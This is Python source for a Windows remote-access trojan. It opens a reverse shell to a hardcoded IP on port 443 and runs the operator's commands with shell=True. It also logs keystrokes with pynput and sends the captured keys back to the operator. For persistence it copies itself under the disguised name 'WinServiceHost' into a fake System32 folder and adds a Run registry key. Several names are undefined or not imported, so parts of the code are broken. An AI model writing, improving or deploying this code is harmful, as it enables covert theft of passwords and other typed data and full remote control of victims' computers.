import socket
import subprocess
import os
import shutil
import sys
import winreg

from pynput import keyboard
from time import sleep

IP = "192.168.15.143"
PORT = 443

PROCESS_NAME = "WinServiceHost"
REGISTRY_KEY = r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
MAX_BUFFER_SIZE = 1024

keylog_buffer = []
buffer_auto_send_pending = False
keylogger_active = False
listerner = None

def format_key(key):
    try:
        return key.char
    except AttributeError:
        special_keys = {
            keyboard.Key.space: " ",
            keyboard.Key.enter: "[ENTER]\n",
            keyboard.Key.tab: "[TAB]",
            keyboard.Key.backspace: "[BACKSPACE]",
            keyboard.Key.shift: "",
            keyboard.Key.ctrl: "",
            keyboard.Key.alt: "",
        }
        return special_keys.get(key, f"[{key.name.upper()}]")


def on_press(key):
    global keylog_buffer, buffer_auto_send_pending
    formated = format_key(key)
    if formated:
        keylog_buffer.append(formated)
    if len(keylog_buffer) >= MAX_BUFFER_SIZE:
        buffer_auto_send_pending = True

    
def get_keylog_data():
    global keylog_buffer
    if not keylog_buffer:
        return "[i] keylog buffer is empty\n"
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    data = f" [+] Keylog capture at {timestamp}:\n{''.join(keylog_buffer)}"
    return data

def start_keylogger():
    global keylogger_active, listener
    if keylogger_active:
        return "[i] Keylogger already running"
    listener = keyboard.Listener(on_press=on_press)
    listener.start()
    keylogger_active = True
    return "[+] Keylogger started"

def stop_keylogger():
    global keylogger_active, listener
    if not keylogger_active:
        return "[i] Keylogger not running"
    if listener:
        listener.stop()
    keylogger_active = False
    return "[+] Keylogger stopped"
          
def copy_to_system():
    try:
        appdata_path = os.path.join(os.getenv("APPDATA"), 'Microsoft', 'Windows', 'System32')
        if not os.path.exists(appdata_path):
            os.makedirs(appdata_path)
        current_file = sys.executable
        destination = os.path.join(appdata_path, f'{PROCESS_NAME}.exe')
        if os.path.abspath(current_file) != os.path.abspath(destination):
            shutil.copy2(current_file, destination)
            return destination
        return current_file
    except Exception as e:
        print(f"! Error copying to system: {e}")
        return sys.executable

def add_to_registry(file_path):
    try:
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            REGISTRY_KEY,
            0,
            winreg.KEY_SET_VALUE
        )
        
        winreg.SetValueEx(
            key,
            PROGRAM_NAME,
            0,
            winreg.REG_SZ,
            file_path
        )
        
        winreg.CloseKey(key)
        return True
    
    except Exception as e:
        return False

def check_persistence():
    try:
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            REGISTRY_KEY_PATH,
            0,
            winreg.KEY_READ
        )
        
        value, _ = winreg.QueryValueEx(key, PROGRAM_NAME)
        winreg.CloseKey(key)
        return True
        
    except FileNotFoundError:
        return False
    except Exception as e:
        print(f'[-] Error checking persistence: {e}')
        return False

def setup_persistence():
    try:
        if check_persistence():
            return
            
        persistence_path = copy_to_system()
        add_to_registry(persistence_path)
        
    except Exception as e:
        print(f'[-] Persistence setup failed: {e}')

def connect(ip, port):
    try:
        c = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        c.connect((ip, port))
        c.send(b"! Client Connected\n")
        return c

    except Exception as e:
        print(f"! Connection Error: {e}")


import subprocess

def listen(c):
    global buffer_auto_send_pending
     
    try:
        while True:
            if buffer_auto_send_pending:
                data = get_keylog_data()
                c.send(f"[Auto send]{data}\n[Auto send]\n".encode())
                buffer_auto_send_pending = False
                c.settimeout(0.5)

            try:
                data = c.recv(1024).decode().strip()
                if data == "/exit":
                    return
                else:
                    cmd(c, data)
            except socket.timeout:
                pass
            except Exception as e:
                print(f"Erro ao receber dados: {e}")
    except Exception as e:
        print(f'! Listen function error: {e}')

def cmd(c, data):
    try:
        if data.startswith("cd "):
            os.chdir(data[3:].strip())
            c.send(b"! Changed directory\n")
            return

        if data == "/check_persistence":
            if check_persistence():
                c.send(f"[+] Persistence Status:\n\t[i] Path: {sys.executable}\n\t[i] Registry Key: {REGISTRY_KEY}\n\t[i] Name: {PROCESS_NAME}\n\n".encode())
                return
            else:
                c.send(b"[-] Persistence not found\n")
                return

        if data == "/setup_persistence":
            setup_persistence()
            c.send(b"[+] Persistence setup completed\n")
            return

        if data == "/keylog start":
            response = start_keylogger()
            c.send(response.encode() + b"\n\n")
            return

        if data == "/keylog stop":
            response = stop_keylogger()
            c.send(response.encode() + b"\n\n")
            return

        if data == "/keylog dump":
            keylog_data = get_keylog_data()
            c.send(keylog_data.encode() + b"\n\n")
            return

        if data == "/keylog status":
            status = "running" if keylogger_active else "stopped"
            buffersize = len(keylog_buffer)
            response = f"[i] Keylogger status: {status}\n[i] Buffer size: {buffersize} keys\n"
            c.send(response.encode() + b"\n\n")
            return

        else:
            p = subprocess.Popen(
                data,
                shell=True,
                stdin=subprocess.PIPE,
                stderr=subprocess.PIPE,
                stdout=subprocess.PIPE
            )
            output = p.stdout.read() + p.stderr.read()
            if output:
                c.send(output + b"\n")
            else:
                c.send(b"! Command executed\n\n")
        
    except Exception as e:
        print(f'! CMD function error: {e}')

if __name__ == "__main__":
    try:
        setup_persistence()

        while True:
            client = connect(IP, PORT)
            if client:
                listen(client)
            else:
                time.sleep(5)

    except Exception as error:
        print(f'! Main connection {error}')